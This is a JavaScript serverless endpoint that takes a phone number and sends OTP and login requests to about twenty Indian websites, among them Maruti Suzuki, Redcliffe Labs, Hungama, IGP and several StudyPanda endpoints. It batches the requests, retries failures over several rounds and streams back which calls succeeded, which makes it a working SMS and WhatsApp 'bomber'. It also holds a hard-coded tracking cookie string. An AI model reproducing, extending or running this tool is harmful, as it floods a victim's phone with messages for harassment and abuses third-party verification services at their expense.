const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 10;
const BATCH_DELAY_MS = 10;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    a("Marutisuzuki","SMS","https://www.marutisuzuki.com/app-service/api/v1/authenticate/send/otp","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","cookie":"kndctr_BC401D6765FB06150A495FF7_AdobeOrg_identity=CiYwNzgwNDczMDg2NjU5OTQ5MjU2ODg0MjM0MzI5NDU1ODE5NjU4NVIRCMv8ufioNBgCKgRJTkQxMAGgAdP8ufioNLABAPABy_y5-Kg0; kndctr_BC401D6765FB06150A495FF7_AdobeOrg_cluster=ind1; AMCV_BC401D6765FB06150A495FF7%40AdobeOrg=MCMID|07804730866599492568842343294558196585; _gcl_au=1.1.858078344.1797696426; _cs_ex=1776845746; _cs_c=0","origin":"https://www.marutisuzuki.com","referer":"https://www.marutisuzuki.com/subscribe/myaccount?srsltid=AY6E963qqeWhQhGXhP9eQ3Gu7JLXJD84WJHGW8Xnj_M0FfE4ScjWAQHR","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobile":n})),
    a("App","SMS","https://app.redcliffelabs.com/api/v1/notification/send_otp/?from=website&is_resend=true","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone_number":n,"short":true,"country_code":"+91","medium":""})),
    a("Chcommunication","SMS","https://chcommunication.api.hungama.com/v1/communication/otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","origin":"https://www.hungama.com","referer":"https://www.hungama.com/","user-agent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"},J({"mobileNo":n,"countryCode":"+91","appCode":"un","messageId":"1","emailId":"","subject":"Register","priority":"1","device":"web","variant":"v1","templateCode":1})),
    a("Api","SMS","https://api.getvisitapp.com/v3/new-auth/login-phone","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phone":n,"countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{"utmSource":"","utmCampaign":"Web LP - labs"},"emailCode":"","evId":""})),
    a("Prod-api","SMS","https://prod-api.refyne.co.in/auth/v3/send-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"channel":"SMS","recipient":n})),
    a("Backend","SMS","https://backend.creditsea.com/api/v1/otp/generate-otp","POST",{"accept":"application/json, text/plain, */*","accept-language":"en-US,en;q=0.9","content-type":"application/json","platform":"CREDITSEA"},J({"fName":null,"lName":null,"phoneNumber":n,"isWebUser":true})),
    a("Igp","SMS","https://www.igp.com/v2/loginSignup","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json; charset=UTF-8","x-requested-with":"XMLHttpRequest"},J({"email":"","mprefix":"91","mob":n,"cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false})),
    a("Physicswallah","SMS","https://physicswallah.studybeepro.in/api/auth/login","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phoneNumber":n,"smsType":"0","fallback":"false"})),
    a("Vidyagram","SMS",`https://vidyagram.studybeepro.site/auth.php?action=send_otp&mobile=${n}`,"GET",{"accept":"*/*","accept-language":"en-US,en;q=0.9"}),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":1,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":0,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Studypanda","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Studypanda","SMS",`https://studypanda.live/api/rwa/get/sendotp?phone=${n}&device_id=59ecd5fb-b744-4efd-bfb7-e35d4a375871`,"GET",{}),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("StudyPanda SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),
    ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

function analyzeResponse(status, txt, ct) {
  const body = (txt || "").trim();
  const low = body.toLowerCase();

  if (status < 200 || status >= 300) {
    return { ok: false, reason: `HTTP ${status}` };
  }
  if (!body) {
    return { ok: false, reason: "Empty body (2xx)" };
  }
  if ((ct || "").includes("text/html") && !/otp|success/i.test(low)) {
    return { ok: false, reason: "HTML page (not API)" };
  }
  if (/"success"\s*:\s*false/i.test(body) || /"status"\s*:\s*false/i.test(body) || /"ok"\s*:\s*false/i.test(body)) {
    return { ok: false, reason: "Soft fail (success:false)" };
  }
  if (/"(error|err|message)"\s*:\s*"/i.test(body) && /invalid|not valid|failed|error|denied|expired|missing|required/i.test(low)) {
    return { ok: false, reason: "Soft fail (error message)" };
  }
  if (/^(invalid|error|failed|unauthorized|forbidden)/i.test(body)) {
    return { ok: false, reason: "Soft fail (" + body.slice(0, 40) + ")" };
  }
  return { ok: true };
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  const ct = r.headers.get("content-type") || "";
  const verdict = analyzeResponse(r.status, txt, ct);

  if (!verdict.ok) {
    const e = new Error(verdict.reason);
    e.httpStatus = r.status;
    e.durationMs = ms;
    e.responseBody = txt.slice(0, 2000);
    throw e;
  }

  return {
    httpStatus: r.status,
    durationMs: ms,
    responseBody: txt.slice(0, 2000),
  };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  let delay = parseInt(url.searchParams.get("delay") || String(BATCH_DELAY_MS), 10);
  if (!Number.isFinite(delay) || delay < 0) delay = BATCH_DELAY_MS;
  if (delay > 5000) delay = 5000;

  let rounds = parseInt(url.searchParams.get("rounds") || "1", 10);
  if (!Number.isFinite(rounds) || rounds < 1) rounds = 1;
  if (rounds > 10) rounds = 10;

  const allApis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: allApis.length, delay, rounds });

      const succeeded = new Map();
      const failedFinal = [];
      let pending = allApis.slice();

      for (let round = 1; round <= rounds && pending.length > 0; round++) {
        send({ event: "round_start", round, total: rounds, attemptCount: pending.length });
        const stillFailing = [];

        for (let i = 0; i < pending.length; i += BATCH_SIZE) {
          const batch = pending.slice(i, i + BATCH_SIZE);

          batch.forEach((cfg, j) => {
            send({
              event: "request_start",
              round,
              index: i + j + 1,
              total: pending.length,
              api: cfg.name,
            });
          });

          const settled = await Promise.allSettled(batch.map(call));

          settled.forEach((o, j) => {
            const cfg = batch[j];
            const { base, endpoint } = splitUrl(cfg.url);

            if (o.status === "fulfilled") {
              const entry = {
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: o.value.httpStatus,
                durationMs: o.value.durationMs,
                response: o.value.responseBody,
                round,
              };
              if (!succeeded.has(cfg.name + "|" + cfg.url)) {
                succeeded.set(cfg.name + "|" + cfg.url, entry);
              }
              send({ event: "result", status: "success", ...entry });
            } else {
              const r = o.reason;
              const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
              stillFailing.push(cfg);
              send({
                event: "result", status: "failed",
                api: cfg.name, type: cfg.type, method: cfg.method,
                base, endpoint, url: cfg.url,
                httpStatus: r?.httpStatus ?? null,
                error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
                response: r?.responseBody || "",
                round,
              });
            }
          });

          const isLastBatch = i + BATCH_SIZE >= pending.length;
          const isLastRound = round === rounds;
          if (delay > 0 && !(isLastBatch && isLastRound)) {
            send({ event: "gap", ms: delay, round });
            await sleep(delay);
          }
        }

        pending = stillFailing;
        send({ event: "round_done", round, remaining: pending.length });
      }

      for (const cfg of pending) {
        const { base, endpoint } = splitUrl(cfg.url);
        failedFinal.push({
          api: cfg.name, type: cfg.type, method: cfg.method,
          base, endpoint, url: cfg.url,
        });
      }

      send({
        event: "done",
        summary: {
          total: allApis.length,
          fulfilled: succeeded.size,
          rejected: failedFinal.length,
          rounds, delay,
          totalDurationMs: Date.now() - t0,
        },
        succeededApis: Array.from(succeeded.values()),
        failedApis: failedFinal,
      });

      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
